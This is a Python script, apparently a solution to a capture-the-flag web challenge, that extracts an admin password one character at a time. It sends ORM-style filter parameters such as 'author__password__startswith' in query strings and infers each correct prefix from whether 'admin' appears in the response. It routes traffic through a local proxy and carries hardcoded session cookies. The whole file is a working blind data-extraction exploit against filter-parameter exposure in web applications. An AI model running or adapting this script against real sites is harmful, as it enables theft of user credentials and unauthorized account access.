import requests
import string
from bs4 import BeautifulSoup
import urllib3
# Target URL
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

url = "https://nosql.web.ingeniums.club/quotes/"

proxies = {
    "http": "http://127.0.0.1:8080",
    "https": "http://127.0.0.1:8080",
}
headers = {
    "Host": "nosql.web.ingeniums.club",
    "Cookie": "csrftoken=wzxe21vut42fFzRzXMshsJjThG1D0Kxo; messages=.eJzVj0EKwjAQRa8yzjpIFT2AS08gUkoJk2mqpBnJNBVvb3RtXQiCrv9_M-_XNbbtWSW2A6taz2gqs6kM7uNkw8lBVk7RDgyS4GJVr5IcGsTGvCLXW4M7IslxBEpsR3bQFTKsqJ-nPv_3HdM3qg_sKBl6OzFoJipRl0O4QRDvyw3J4_L3lh44kBTguW7xv34z3eYOSqTqcQ:1tlQQj:E4AmCMLzzEX4EVK1ExGZMtF-5YDulXwc-bk6eWKo9e4; sessionid=6a7wfdn2hlebn501yn304l35rjkofxm9",
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:135.0) Gecko/20100101 Firefox/135.0",
    "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
    "Accept-Language": "en-US,en;q=0.5",
    "Accept-Encoding": "gzip, deflate, br",
    "Upgrade-Insecure-Requests": "1",
    "Sec-Fetch-Dest": "document",
    "Sec-Fetch-Mode": "navigate",
    "Sec-Fetch-Site": "none",
    "Sec-Fetch-User": "?1",
    "Priority": "u=0, i",
    "Te": "trailers",
    "Connection": "keep-alive"
}

# Characters to test (you can expand this to include uppercase, numbers, and special characters)
chars = string.ascii_lowercase + string.digits + string.ascii_uppercase + "/!@#$%^&*()_+-=[]{}|;:,.<>?"

# Known username (replace with the actual username)
username = "admin"

# Initialize the password
password = ""

# Function to test a password prefix
def test_password_prefix(prefix):
    params = {
        "author__username__contains": username,
        "author__password__startswith": prefix
    }
    response = requests.get(url, params=params, proxies=proxies ,verify=False, headers=headers)
    
    # Check if the response contains quotes (indicating a valid prefix)
    if response.status_code == 200 and "admin" in response.text:
        return True
    return False

# Brute-force the password
while True:
    found_char = False
    for char in chars:
        test_prefix = password + char
        print(f"Testing: {test_prefix}")
        
        if test_password_prefix(test_prefix):
            password += char
            print(f"Found character: {char} | Current password: {password}")
            found_char = True
            break
    
    # If no character was found, exit the loop
    if not found_char:
        print("Password brute-forcing complete!")
        break

print(f"Final password: {password}")